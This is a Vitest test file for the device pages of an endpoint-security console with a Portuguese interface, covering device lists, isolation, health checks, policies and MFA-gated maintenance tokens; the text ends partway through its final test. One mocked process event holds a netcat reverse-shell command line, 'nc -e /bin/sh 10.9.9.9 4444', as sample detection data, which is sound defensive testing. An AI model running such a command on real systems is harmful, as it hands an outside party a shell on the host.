import { screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it, vi } from 'vitest';
import { alertFixture, deviceFixture } from '../../test/fixtures';
import { installFetch, json, sessionRoutes, type Route } from '../../test/mockFetch';
import { renderApp } from '../../test/render';

function deviceRoutes(device = deviceFixture()): Route[] {
  return [
    ['GET', `/api/devices/${device.id}`, () => json(200, device)],
    [
      'GET',
      `/api/devices/${device.id}/policy`,
      () =>
        json(200, {
          effective: { feature_flags: { policy_id: 'p1', policy: 'Base', version: 3, scope: 'tenant' } },
          announced_kinds: 'feature_flags,data_collection',
          desired: { status: 'signed', rev: 7, seq: 12, signed_at: '2026-10-21T18:00:00Z', error: null, chunks: [] },
          applied: { rev: 6, has_error: true, rollbacks: 1, last_check: '2026-10-21T20:00:00Z' },
          in_sync: false,
        }),
    ],
    [
      'GET',
      `/api/devices/${device.id}/timeline`,
      () =>
        json(200, {
          buckets: [
            { ts: '2026-10-21T19:00:00Z', feed: 'process_events', count: 40 },
            { ts: '2026-10-21T19:00:00Z', feed: 'dns_events', count: 10 },
            { ts: '2026-10-21T20:00:00Z', feed: 'process_events', count: 5 },
          ],
        }),
    ],
    ['GET', '/api/actions', () => json(200, { items: [], total: 0 })],
    ['GET', `/api/devices/${device.id}/maintenance-tokens`, () => json(200, { items: [] })],
  ];
}

const HEALTH_DETAIL = {
  state: 'warning',
  reasons: ['datafeed_quota_exceeded'],
  evaluated_at: '2026-10-21T20:31:00Z',
  checks: [
    { key: 'presence', state: 'ok', codes: ['online'], metrics: { last_seen_at: '2026-10-21T20:30:00Z', seconds_since: 30 } },
    { key: 'status', state: 'ok', codes: ['status_recent'], metrics: { last_status_at: '2026-10-21T20:30:00Z' } },
    { key: 'sensor', state: 'ok', codes: ['sensor_connected'], metrics: { state: 'connected', programsAttached: 159, lostSamples: 0 } },
    { key: 'log_sources', state: 'off', codes: ['log_sources_off'], metrics: {} },
    {
      key: 'datafeed',
      state: 'warning',
      codes: ['datafeed_quota_exceeded'],
      metrics: { enabled: true, dailyDataLimitExceeded: true, dailyLimitBytes: 524288000, usedBytes: 524288001 },
    },
    { key: 'policy', state: 'ok', codes: ['policy_applied'], metrics: { revApplied: '5-abc', hasError: false } },
  ],
};

function deviceFacets() {
  return () =>
    json(200, {
      total: 2,
      facets: {
        health: [
          { value: 'good', count: 1 },
          { value: 'warning', count: 0 },
          { value: 'bad', count: 1 },
          { value: 'unknown', count: 0 },
        ],
        online: [
          { value: 'true', count: 1 },
          { value: 'false', count: 1 },
        ],
        state: [
          { value: 'active', count: 1 },
          { value: 'blocked', count: 1 },
          { value: 'deregistered', count: 0 },
          { value: 'revoked', count: 0 },
        ],
        isolation: [
          { value: 'not_isolated', count: 2 },
          { value: 'isolation_pending', count: 0 },
          { value: 'isolated', count: 0 },
          { value: 'release_pending', count: 0 },
          { value: 'unknown', count: 0 },
        ],
        os: [{ value: 'Ubuntu 24.04', count: 2 }],
        group: [{ value: 'web', count: 2 }],
        agent_version: [{ value: '1.4.0', count: 2 }],
        tag: [{ value: 'env:prod', count: 2 }],
      },
    });
}

const LIST = [
  deviceFixture({ health: { state: 'good', reasons: [] }, open_alerts: { count: 2, max_severity: 'critical' } } as object),
  deviceFixture({
    id: 'd2',
    hostname: 'db-01',
    state: 'blocked',
    online: false,
    health: { state: 'bad', reasons: ['policy_error'] },
    open_alerts: { count: 0, max_severity: null },
  } as object),
];


function effectiveFixture(types: object[]) {
  return {
    device_id: 'd1',
    hostname: 'web-01',
    types,
    manifest: null,
    applied: { rev: null, has_error: null, rollbacks: null, last_check: null },
    in_sync: false,
    announced_kinds: [],
    not_announced: [],
    withheld: [],
  };
}

function effectiveType(type: string, policy: object | null, why: string, extra: object = {}) {
  return {
    type,
    label: type,
    policy,
    version: policy ? 1 : null,
    why,
    matched_target: null,
    chunks: [],
    skipped: [],
    desired_rev: null,
    applied_rev: null,
    in_sync: false,
    ...extra,
  };
}

describe('Dispositivos', () => {
  it('lists devices with health, facets with counts and filters kept in the URL', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('viewer'),
      ['GET', '/api/devices', () => json(200, { items: LIST, total: 2 })],
      ['GET', '/api/devices/facets', deviceFacets()],
    ]);
    renderApp('/devices?tag=env:prod');
    expect(await screen.findByRole('link', { name: 'web-01' })).toHaveAttribute('href', '/devices/d1');
    const table = screen.getByRole('table', { name: 'Lista de dispositivos' });
    expect(within(table).getByText('Bloqueado')).toBeInTheDocument();
    expect(within(table).getByText('Ruim')).toBeInTheDocument();
    expect(within(table).getByText('Erro ao aplicar a política')).toBeInTheDocument();
    expect(within(table).getByRole('link', { name: /2 detecções abertas, a mais grave Crítica/ })).toHaveAttribute(
      'href',
      '/alerts?device_id=d1',
    );
    // The URL filter is sent to both endpoints.
    expect(mock.to('GET', '/api/devices')[0].query.get('tag')).toBe('env:prod');
    expect(mock.to('GET', '/api/devices/facets')[0].query.get('tag')).toBe('env:prod');

    const panel = screen.getByRole('complementary', { name: 'Filtros de dispositivos' });
    const bad = await within(panel).findByRole('checkbox', { name: 'Ruim' });
    expect(bad).toHaveAccessibleDescription('1');
    await user.click(bad);
    await user.click(within(panel).getByRole('checkbox', { name: 'Offline' }));
    const search = screen.getByRole('search', { name: 'Buscar dispositivos' });
    await user.type(within(search).getByLabelText('Hostname'), 'db');
    await user.click(within(search).getByRole('button', { name: 'Buscar' }));
    await user.selectOptions(within(search).getByLabelText('Ordenar por'), 'health');

    await vi.waitFor(() => expect(mock.to('GET', '/api/devices').at(-1)!.query.get('sort')).toBe('health'));
    expect(Object.fromEntries(mock.to('GET', '/api/devices').at(-1)!.query)).toEqual({
      health: 'bad',
      online: 'false',
      tag: 'env:prod',
      q: 'db',
      sort: 'health',
      limit: '50',
      offset: '0',
    });
    expect(Object.fromEntries(mock.to('GET', '/api/devices/facets').at(-1)!.query)).toEqual({
      health: 'bad',
      online: 'false',
      tag: 'env:prod',
      q: 'db',
    });
    // Viewers have no bulk selection.
    expect(screen.queryByRole('checkbox', { name: /Selecionar/ })).not.toBeInTheDocument();
  });

  it('the Sistema column shows the platform’s mark (named) and the distribution’s name', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      [
        'GET',
        '/api/devices',
        () =>
          json(200, {
            items: [LIST[0], deviceFixture({ id: 'w1', hostname: 'win-01', os: 'windows', os_name: 'Windows Server 2022' })],
            total: 2,
          }),
      ],
      ['GET', '/api/devices/facets', deviceFacets()],
    ]);
    renderApp('/devices');
    const table = await screen.findByRole('table', { name: 'Lista de dispositivos' });
    const linux = (await within(table).findByRole('link', { name: 'web-01' })).closest('tr')!;
    expect(within(linux).getByRole('img', { name: 'Linux' })).toBeInTheDocument();
    expect(linux).toHaveTextContent('Ubuntu 24.04');
    const windows = within(table).getByRole('link', { name: 'win-01' }).closest('tr')!;
    expect(within(windows).getByRole('img', { name: 'Windows' })).toBeInTheDocument();
    expect(windows).toHaveTextContent('Windows Server 2022');
  });

  it('bulk isolation (responder) and group/tags (admin) go to the bulk endpoints', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('admin'),
      ['GET', '/api/devices', () => json(200, { items: LIST, total: 2 })],
      ['GET', '/api/devices/facets', deviceFacets()],
      [
        'POST',
        '/api/devices/bulk-actions',
        () => json(201, { created: [{ id: 'x1' }], skipped: [{ device_id: 'd2', reason: 'device is blocked' }] }),
      ],
      ['POST', '/api/devices/bulk-update', () => json(200, { updated: 2, matched: 2 })],
    ]);
    renderApp('/devices');
    await screen.findByRole('link', { name: 'web-01' });
    await user.click(screen.getByRole('checkbox', { name: 'Selecionar todos desta página' }));
    const bar = screen.getByRole('region', { name: 'Ações em lote' });
    expect(within(bar).getByText('2 selecionados')).toBeInTheDocument();

    await user.click(within(bar).getByRole('button', { name: 'Isolar' }));
    let dialog = screen.getByRole('dialog');
    expect(dialog).toHaveTextContent('Isolar 2 dispositivos da rede?');
    await user.type(within(dialog).getByLabelText(/Motivo/), 'contenção do surto');
    await user.click(within(dialog).getByRole('button', { name: 'Isolar' }));
    expect(await screen.findByText(/Ordem de isolamento enviada a 1 dispositivo\. 1 ignorado /)).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/bulk-actions')[0].body).toEqual({
      device_ids: ['d1', 'd2'],
      app_id: 'ISOLATION',
      kind: 'Isolation',
      payload: { enabled: true },
      reason: 'contenção do surto',
    });

    await user.click(screen.getByRole('checkbox', { name: 'Selecionar web-01' }));
    await user.click(screen.getByRole('button', { name: 'Grupo e tags' }));
    dialog = screen.getByRole('dialog');
    await user.type(within(dialog).getByLabelText('Mover para o grupo'), 'linux');
    await user.type(within(dialog).getByLabelText(/Adicionar tags/), 'team=blue');
    await user.type(within(dialog).getByLabelText(/Remover tags/), 'env');
    await user.click(within(dialog).getByRole('button', { name: 'Aplicar' }));
    expect(await screen.findByText('2 dispositivos atualizados.')).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/bulk-update')[0].body).toEqual({
      device_ids: ['d1'],
      group: 'linux',
      add_tags: { team: 'blue' },
      remove_tags: ['env'],
    });
  });

  it('analysts see the list but no bulk actions', async () => {
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/devices', () => json(200, { items: LIST, total: 2 })],
      ['GET', '/api/devices/facets', deviceFacets()],
    ]);
    renderApp('/devices');
    await screen.findByRole('link', { name: 'web-01' });
    expect(screen.queryByRole('checkbox', { name: /Selecionar/ })).not.toBeInTheDocument();
  });

  it('device page: health breakdown, worst open detection and tabs kept in the URL', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ...deviceRoutes(
        deviceFixture({
          isolation_state: 'isolation_pending',
          isolation_changed_at: '2026-10-21T20:29:00Z',
          health: HEALTH_DETAIL,
          open_alerts: {
            count: 3,
            max_severity: 'critical',
            top: { id: 'a9', title: 'Shell reverso', severity: 'critical', last_seen: '2026-10-21T20:00:00Z' },
          },
        } as object),
      ),
      [
        'GET',
        '/api/devices/d1/effective-policies',
        () => json(200, effectiveFixture([effectiveType('exclusions', { id: 'p1', name: 'Base', is_base: true }, 'Política base')])),
      ],
      ['GET', '/api/alerts', () => json(200, { items: [alertFixture(9, { title: 'Shell reverso' })], next_cursor: null })],
    ]);
    renderApp('/devices/d1');
    expect(await screen.findByRole('heading', { name: 'web-01', level: 1 })).toBeInTheDocument();
    expect(screen.getByText(/Isolamento pendente · aguardando o agente/)).toBeInTheDocument();
    expect(screen.getByText(/ainda NÃO confirmado pelo agente/)).toBeInTheDocument();
    expect(screen.queryByText(/^Isolado$/)).not.toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Shell reverso' })).toHaveAttribute('href', '/alerts/a9');
    expect(screen.getByRole('link', { name: 'e mais 2' })).toHaveAttribute('href', '/alerts?device_id=d1');

    expect(screen.getByRole('heading', { name: 'Identificação e estado' })).toBeInTheDocument();
    expect(screen.queryByRole('region', { name: 'Saúde do agente' })).not.toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Abrir diagnóstico' }));
    const checks = screen.getByRole('list', { name: 'Verificações de saúde que exigem atenção' });
    const metricDisclosure = within(checks).getByText('Métricas do agente').closest('details')!;
    expect(metricDisclosure).not.toHaveAttribute('open');
    await user.click(within(checks).getByText('Métricas do agente'));
    expect(within(checks).getByText('Envio de telemetria')).toBeInTheDocument();
    expect(within(checks).getAllByText(/Cota diária esgotada/).length).toBeGreaterThan(0);
    expect(within(checks).getAllByText('500.0 MiB')).toHaveLength(2);
    const trail = screen.getByRole('navigation', { name: 'Trilha de navegação' });
    expect(within(trail).getByText('Diagnóstico')).toHaveAttribute('aria-current', 'page');

    // one tab per task (analyst): 7 tabs plus Contêineres on a container host, in one row like the other consoles
    const names = screen.getAllByRole('tab').map((t) => t.textContent?.replace(/\d+$/, ''));
    // (the fixture is a Linux host that may run containers, so Contêineres shows too)
    expect(names).toEqual(['Visão geral', 'Detecções', 'Atividade', 'Usuários', 'Contêineres', 'Proteção', 'Resposta', 'Diagnóstico']);
    // "Proteção" gathers what the host enforces and the policies behind it: a second row of links, each its address
    await user.click(screen.getByRole('tab', { name: 'Proteção' }));
    const parts = screen.getByRole('navigation', { name: 'Partes de Proteção' });
    expect(within(parts).getByRole('link', { name: 'Controles do host' })).toHaveAttribute('aria-current', 'page');
    await user.click(within(parts).getByRole('link', { name: 'Políticas em vigor' }));
    expect(within(parts).getByRole('link', { name: 'Políticas em vigor' })).toHaveAttribute('aria-current', 'page');
    expect(within(screen.getByRole('navigation', { name: 'Trilha de navegação' })).getByText('Proteção · Políticas em vigor')).toBeInTheDocument();
    expect(await screen.findByRole('table', { name: 'Política efetiva por tipo' })).toBeInTheDocument();
    expect(await screen.findByText('Fora de sincronia')).toBeInTheDocument();
    expect(screen.getAllByRole('link', { name: 'Base' })[0]).toHaveAttribute('href', '/policies/p1');

    await user.click(screen.getByRole('tab', { name: 'Atividade' }));
    expect(within(screen.getByRole('navigation', { name: 'Partes de Atividade' })).getByRole('link', { name: 'Linha do tempo' })).toHaveAttribute('aria-current', 'page');
    expect(await screen.findByRole('img', { name: /2 intervalos/ })).toBeInTheDocument();

    await user.click(screen.getByRole('tab', { name: /Detecções/ }));
    expect(await screen.findByRole('table', { name: 'Detecções do dispositivo' })).toBeInTheDocument();
    expect(mock.to('GET', '/api/alerts').at(-1)!.query.get('status')).toBe('new,in_progress');
    expect(mock.to('GET', '/api/alerts').at(-1)!.query.get('device_id')).toBe('d1');
  });

  it('effective policies per type when the Policies feature serves them', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(),
      [
        'GET',
        '/api/devices/d1/effective-policies',
        () =>
          json(200, {
            ...effectiveFixture([
              effectiveType('threat_protection', { id: 'p7', name: 'Servidores web', is_base: false }, 'grupo web'),
              effectiveType('exclusions', { id: 'p0', name: 'Base', is_base: true }, 'Política base'),
            ]),
            withheld: [{ kind: 'feature_flags', reason: 'sensor_not_configured' }],
          }),
      ],
    ]);
    renderApp('/devices/d1?tab=policies');
    expect(await screen.findByRole('link', { name: 'Servidores web' })).toHaveAttribute('href', '/policies/p7');
    expect(screen.getByText('grupo web')).toBeInTheDocument();
    expect(screen.getByRole('table', { name: 'Política efetiva por tipo' })).toHaveTextContent('Política base');
    expect(screen.getByText(/não tem o sensor eBPF configurado/)).toBeInTheDocument();
  });

  it('reads the agent policy attributes as the strings they are ("false" is not an error)', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ['GET', '/api/devices/d1', () => json(200, deviceFixture())],
      ['GET', '/api/devices/d1/effective-policies', () => json(200, effectiveFixture([]))],
      [
        'GET',
        '/api/devices/d1/policy',
        () =>
          json(200, {
            effective: {},
            announced_kinds: 'feature_flags',
            desired: null,
            applied: { rev: '7-9f2c', has_error: 'false', rollbacks: '0', last_check: '1792667786' },
            in_sync: false,
          }),
      ],
    ]);
    renderApp('/devices/d1?tab=policies');
    const applied = (await screen.findByText('Erro na aplicação')).closest('.kv-row') as HTMLElement;
    expect(within(applied).getByText('Não')).toBeInTheDocument();
    const check = screen.getByText('Última verificação').closest('.kv-row') as HTMLElement;
    expect(check).not.toHaveTextContent('1792667786');
    expect(within(check).getByRole('time')).toHaveAttribute('datetime', new Date(1792667786 * 1000).toISOString());
  });

  it('sensor drops of the window apart from the lifetime counters, log files the distro lacks, host addresses', async () => {
    const health = {
      state: 'bad',
      reasons: ['sensor_alerts_dropped', 'sensor_events_dropped'],
      evaluated_at: '2026-10-23T15:00:00Z',
      checks: [
        {
          key: 'sensor',
          state: 'bad',
          codes: ['sensor_alerts_dropped', 'sensor_events_dropped'],
          metrics: {
            state: 'connected',
            alertsDropped: 67,
            eventsDroppedRate: 10409,
            windowAlertsDropped: 3,
            windowEventsDropped: 91,
            sensorRestarted: false,
          },
        },
        {
          key: 'log_sources',
          state: 'ok',
          codes: ['log_sources_ok'],
          metrics: { sources: 7, active: 2, missing: 5, disabled: 0, inactive: 0 },
        },
      ],
    };
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          health,
          agent_version: '3.1.0-dev.6',
          ip_addresses: ['192.0.2.200', '2001:db8::200'],
          mac_addresses: ['bc:24:11:aa:bb:cc'],
          is_server: true,
        } as object),
      ),
      ['GET', '/api/devices/d1/effective-policies', () => json(200, effectiveFixture([]))],
      ['GET', '/api/alerts', () => json(200, { items: [], next_cursor: null })],
    ]);
    renderApp('/devices/d1');
    const user = userEvent.setup();
    await user.click(await screen.findByRole('button', { name: 'Abrir diagnóstico' }));
    const checks = await screen.findByRole('list', { name: 'Verificações de saúde que exigem atenção' });
    await user.click(within(checks).getByText('Métricas do agente'));
    expect(within(checks).getByText(/descartou alertas desde o status anterior/)).toBeInTheDocument();
    expect(within(checks).getByText(/descartou eventos de telemetria desde o status anterior/)).toBeInTheDocument();
    const window = within(checks).getByText('Alertas descartados desde o status anterior').parentElement as HTMLElement;
    expect(window).toHaveTextContent('3');
    const lifetime = within(checks).getByText('Alertas descartados (desde o início do sensor)').parentElement as HTMLElement;
    expect(lifetime).toHaveTextContent('67');
    await user.click(screen.getByText(/Demais verificações \(/));
    const rest = screen.getByRole('list', { name: 'Demais verificações de saúde' });
    await user.click(within(rest).getByText('Métricas do agente'));
    expect(within(rest).getByText('Inexistentes nesta distribuição').parentElement).toHaveTextContent('5');
    await user.click(screen.getByRole('tab', { name: 'Visão geral' }));
    expect(screen.getByText('192.0.2.200, 2001:db8::200')).toBeInTheDocument();
    expect(screen.getByText('bc:24:11:aa:bb:cc')).toBeInTheDocument();
    expect(screen.getByText('Servidor')).toBeInTheDocument();
    expect(screen.getAllByText('3.1.0-dev.6').length).toBeGreaterThan(0);
  });

  it('processes tab lists recent process events with a link to the tree', async () => {
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ...deviceRoutes(),
      [
        'POST',
        '/api/search/events',
        () =>
          json(200, {
            items: [
              {
                event_id: 'e1',
                feed: 'process_events',
                device_id: 'd1',
                hostname: 'web-01',
                observed_at: '2026-10-21T20:00:00Z',
                received_at: null,
                time_flag: null,
                columns: { pid: '300', path: '/usr/bin/nc', cmdline: 'nc -e /bin/sh 10.9.9.9 4444', username: 'root' },
              },
            ],
            next_cursor: null,
            took_ms: 3,
          }),
      ],
    ]);
    renderApp('/devices/d1?tab=processes');
    expect(await screen.findByText('nc -e /bin/sh 10.9.9.9 4444')).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Árvore' })).toHaveAttribute(
      'href',
      `/devices/d1?tab=processes&pid=300&at=${encodeURIComponent('2026-10-21T20:00:00Z')}`,
    );
    expect(mock.to('POST', '/api/search/events')[0].body).toMatchObject({ feed: 'process_events', device_id: 'd1', limit: 50 });
  });

  it('keeps response in one menu and leaves SQL in Live Discover', async () => {
    const user = userEvent.setup();
    installFetch([...sessionRoutes('responder'), ...deviceRoutes()]);
    // an older device link (Portuguese, response tab) opens the actions history
    renderApp('/dispositivos/d1?aba=resposta');
    expect(await screen.findByRole('tab', { name: 'Resposta' })).toHaveAttribute('aria-selected', 'true');
    expect(within(screen.getByRole('navigation', { name: 'Partes de Resposta' })).getByRole('link', { name: 'Histórico de ações' })).toHaveAttribute('aria-current', 'page');
    await user.click(screen.getByText('Ações do dispositivo', { exact: true }));
    expect(screen.getByRole('button', { name: 'Live Response' })).toBeEnabled();
    expect(screen.queryByRole('button', { name: 'Liberar isolamento' })).not.toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Outras ações' }));
    const form = await screen.findByRole('form', { name: 'Executar ação no dispositivo' });
    expect(within(form).queryByRole('option', { name: /LiveQuery|Executar comandos|Liberar isolamento/ })).not.toBeInTheDocument();
  });

  it('shows the responder warning in health and in the device menu', async () => {
    const user = userEvent.setup();
    const health = { state: 'bad', reasons: ['responder_unavailable'], checks: [
      { key: 'responder', state: 'bad', codes: ['responder_unavailable'], metrics: {} },
    ] };
    installFetch([...sessionRoutes('responder'), ...deviceRoutes(deviceFixture({ health } as object))]);
    renderApp('/devices/d1?tab=diagnostics');
    const checks = await screen.findByRole('list', { name: 'Verificações de saúde que exigem atenção' });
    expect(within(checks).getByText('Serviço de resposta (root)')).toBeInTheDocument();
    await user.click(screen.getByText('Ações do dispositivo', { exact: true }));
    expect(screen.getByText('As ações de resposta vão falhar neste host: responder indisponível.')).toBeVisible();
  });

  it('admin edits group and tags, and revoking asks for the hostname', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('admin'),
      ...deviceRoutes(),
      ['PATCH', '/api/devices/d1', () => json(200, deviceFixture({ group: 'db', tags: { env: 'stg', team: 'blue' } }))],
      ['POST', '/api/devices/d1/revoke', () => json(200, deviceFixture({ state: 'revoked' }))],
    ]);
    // Group/tags and block/revoke moved from the overview to the "Administração" tab.
    renderApp('/devices/d1?tab=admin');
    const form = await screen.findByRole('form', { name: 'Grupo e tags' });
    await user.clear(within(form).getByLabelText('Grupo'));
    await user.type(within(form).getByLabelText('Grupo'), 'db');
    const tags = within(form).getByLabelText('Tags (chave=valor, uma por linha)');
    await user.clear(tags);
    await user.type(tags, 'env=stg\nteam=blue');
    await user.click(within(form).getByRole('button', { name: 'Salvar grupo e tags' }));
    expect(await screen.findByText('Grupo e tags atualizados.')).toBeInTheDocument();
    expect(mock.to('PATCH', '/api/devices/d1')[0].body).toEqual({ group: 'db', tags: { env: 'stg', team: 'blue' } });

    await user.click(screen.getByRole('button', { name: 'Revogar' }));
    const dialog = screen.getByRole('dialog');
    const confirm = within(dialog).getByRole('button', { name: 'Revogar definitivamente' });
    expect(confirm).toBeDisabled();
    await user.type(within(dialog).getByLabelText(/Para confirmar, digite/), 'web-01');
    await user.click(confirm);
    expect(await screen.findByText('Dispositivo revogado.')).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/d1/revoke')).toHaveLength(1);
  });

  it('maintenance token: admin asks with a fresh MFA code and only downloads their own signed token', async () => {
    const user = userEvent.setup();
    const me = '11111111-1111-4111-8111-111111111111';
    const token = (over: Record<string, unknown>) => ({
      id: 't1',
      device_id: 'd1',
      device_hostname: 'web-01',
      purpose: 'uninstall',
      reason: 'decommission of web-01',
      state: 'signed',
      error: null,
      not_before: '2026-10-24T10:00:00Z',
      not_after: '2026-10-24T14:00:00Z',
      requested_by: me,
      created_at: '2026-10-24T10:00:00Z',
      signed_at: '2026-10-24T10:00:01Z',
      key_id: 'action-k1',
      ...over,
    });
    const mock = installFetch([
      ...sessionRoutes('admin'),
      ...deviceRoutes().filter(([, p]) => p !== '/api/devices/d1/maintenance-tokens'),
      [
        'GET',
        '/api/devices/d1/maintenance-tokens',
        () =>
          json(200, {
            items: [
              token({}),
              token({ id: 't2', requested_by: 'someone-else' }),
              token({ id: 't4', state: 'downloaded', downloaded_at: '2026-10-24T10:05:00Z' }),
            ],
          }),
      ],
      ['POST', '/api/devices/d1/maintenance-tokens', () => json(201, token({ id: 't3', state: 'queued' }))],
    ]);
    renderApp('/devices/d1');
    // The uninstall token lives in the "Administração" tab, out of the overview.
    await userEvent.click(await screen.findByRole('tab', { name: 'Administração' }));
    const form = await screen.findByRole('form', { name: 'Pedir token de manutenção' });
    const submit = within(form).getByRole('button', { name: 'Pedir token para desinstalar' });
    await user.type(within(form).getByLabelText('Motivo (fica na auditoria)'), 'decommission of web-01');
    expect(submit).toBeDisabled(); // no MFA code yet
    await user.type(within(form).getByLabelText('Código do autenticador (MFA)'), '12a3456');
    expect(submit).toBeEnabled();
    await user.click(submit);
    expect(await screen.findByText(/Token pedido/)).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/d1/maintenance-tokens')[0].body).toEqual({
      purpose: 'uninstall',
      reason: 'decommission of web-01',
      validity_hours: 4,
      mfa_code: '123456',
    });
    // two signed tokens listed, only the current admin's can be downloaded; a downloaded one never again (B2)
    expect(await screen.findAllByText('Pronto para baixar')).toHaveLength(2);
    expect(screen.getByText('Baixado (não fica guardado)')).toBeInTheDocument();
    expect(screen.getAllByRole('button', { name: 'Baixar' })).toHaveLength(1);
  });

  it('maintenance mode (Linux, agent §18.2): asks for a "maintenance" token with the window duration', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('admin'),
      ...deviceRoutes(),
      ['POST', '/api/devices/d1/maintenance-tokens', () => json(201, { id: 'm1', state: 'queued' })],
    ]);
    renderApp('/devices/d1');
    await userEvent.click(await screen.findByRole('tab', { name: 'Administração' }));
    const form = await screen.findByRole('form', { name: 'Pedir token de manutenção' });
    await user.selectOptions(within(form).getByLabelText('Para quê'), 'maintenance');
    expect(screen.getByText(/sensor-installer maintenance start/)).toBeInTheDocument();
    const hours = within(form).getByLabelText('Duração da janela (horas)');
    await user.clear(hours);
    await user.type(hours, '2');
    await user.type(within(form).getByLabelText('Motivo (fica na auditoria)'), 'troca de kernel no web-01');
    await user.type(within(form).getByLabelText('Código do autenticador (MFA)'), '654321');
    await user.click(within(form).getByRole('button', { name: 'Pedir token do modo manutenção' }));
    expect(await screen.findByText(/Token pedido/)).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/d1/maintenance-tokens')[0].body).toEqual({
      purpose: 'maintenance',
      reason: 'troca de kernel no web-01',
      validity_hours: 2,
      mfa_code: '654321',
    });
  });

  it('analysts never see the maintenance token card', async () => {
    installFetch([...sessionRoutes('analyst'), ...deviceRoutes()]);
    renderApp('/devices/d1');
    expect(await screen.findByText('Visão geral')).toBeInTheDocument();
    expect(screen.queryByText('Token de manutenção (desinstalar ou parar o agente)')).not.toBeInTheDocument();
    expect(screen.queryByRole('tab', { name: 'Administração' })).not.toBeInTheDocument();
  });

  it('a capable Windows agent offers MFA authorization for password reset without collecting the host password', async () => {
    const user = userEvent.setup();
    const windows = { ...deviceFixture(), os: 'windows', status: { capabilities: { schema: '1', tamperPasswordReset: 'true' } } };
    const mock = installFetch([
      ...sessionRoutes('admin'),
      ...deviceRoutes().filter(([, p]) => p !== '/api/devices/d1'),
      ['GET', '/api/devices/d1', () => json(200, windows)],
      ['POST', '/api/devices/d1/maintenance-tokens', () => json(201, { id: 'reset-1', state: 'queued' })],
    ]);
    renderApp('/devices/d1');
    await user.click(await screen.findByRole('tab', { name: 'Administração' }));
    const form = await screen.findByRole('form', { name: 'Pedir token de manutenção' });
    expect(within(form).queryByLabelText(/senha nova/i)).not.toBeInTheDocument();
    await user.type(within(form).getByLabelText('Motivo (fica na auditoria)'), 'IR-77 redefinir senha do host');
    const submit = within(form).getByRole('button', { name: 'Pedir autorização para redefinir senha' });
    expect(submit).toBeDisabled();
    await user.type(within(form).getByLabelText('Código do autenticador (MFA)'), '123456');
    await user.click(submit);
    await screen.findByText(/Token pedido/);
    expect(mock.to('POST', '/api/devices/d1/maintenance-tokens')[0].body).toEqual({
      purpose: 'maintenance', reason: 'IR-77 redefinir senha do host', validity_hours: 4, mfa_code: '123456',
    });
  });
});

describe('Dispositivos: estados, colunas e trilha', () => {
  const facetRoute: Route = ['GET', '/api/devices/facets', () => json(200, { total: 0, facets: {} })];

  it('an empty tenant points the admin to the installer; filters offer to be cleared', async () => {
    const user = userEvent.setup();
    installFetch([...sessionRoutes('admin'), ['GET', '/api/devices', () => json(200, { items: [], total: 0 })], facetRoute]);
    renderApp('/devices');
    expect(await screen.findByText('Nenhum dispositivo registrado ainda')).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Gerar o comando de instalação' })).toHaveAttribute('href', '/install');
    await user.type(within(screen.getByRole('search', { name: 'Buscar dispositivos' })).getByLabelText('Hostname'), 'zz');
    await user.click(within(screen.getByRole('search', { name: 'Buscar dispositivos' })).getByRole('button', { name: 'Buscar' }));
    expect(await screen.findByText('Nenhum dispositivo com estes filtros')).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Limpar os filtros' }));
    expect(await screen.findByText('Nenhum dispositivo registrado ainda')).toBeInTheDocument();
  });

  it('a viewer gets no installer shortcut', async () => {
    installFetch([...sessionRoutes('viewer'), ['GET', '/api/devices', () => json(200, { items: [], total: 0 })], facetRoute]);
    renderApp('/devices');
    expect(await screen.findByText('Nenhum dispositivo registrado ainda')).toBeInTheDocument();
    expect(screen.queryByRole('link', { name: 'Gerar o comando de instalação' })).not.toBeInTheDocument();
  });

  it('a list error offers to try again', async () => {
    installFetch([...sessionRoutes('viewer'), ['GET', '/api/devices', () => json(503, { error: { code: 'x', message: 'y' } })], facetRoute]);
    renderApp('/devices');
    expect(await screen.findByRole('button', { name: 'Tentar de novo' })).toBeInTheDocument();
  });

  it('columns can be hidden and the choice is remembered', async () => {
    const user = userEvent.setup();
    installFetch([...sessionRoutes('viewer'), ['GET', '/api/devices', () => json(200, { items: [deviceFixture()], total: 1 })], facetRoute]);
    const { unmount } = renderApp('/devices');
    const table = await screen.findByRole('table', { name: 'Lista de dispositivos' });
    expect(within(table).getByRole('columnheader', { name: 'Grupo' })).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Colunas' }));
    await user.click(screen.getByRole('checkbox', { name: 'Grupo' }));
    expect(within(table).queryByRole('columnheader', { name: 'Grupo' })).not.toBeInTheDocument();
    unmount();
    renderApp('/devices');
    const again = await screen.findByRole('table', { name: 'Lista de dispositivos' });
    expect(within(again).queryByRole('columnheader', { name: 'Grupo' })).not.toBeInTheDocument();
    window.localStorage.clear();
  });

  it('the device page has a trail back to the list and flags a confirmed isolation', async () => {
    const device = deviceFixture({ isolation_state: 'isolated', isolation_changed_at: '2026-10-21T18:00:00Z' });
    installFetch([...sessionRoutes('viewer'), ...deviceRoutes(device)]);
    renderApp(`/devices/${device.id}`);
    expect(await screen.findByRole('heading', { name: device.hostname, level: 1 })).toBeInTheDocument();
    const trail = screen.getByRole('navigation', { name: 'Trilha de navegação' });
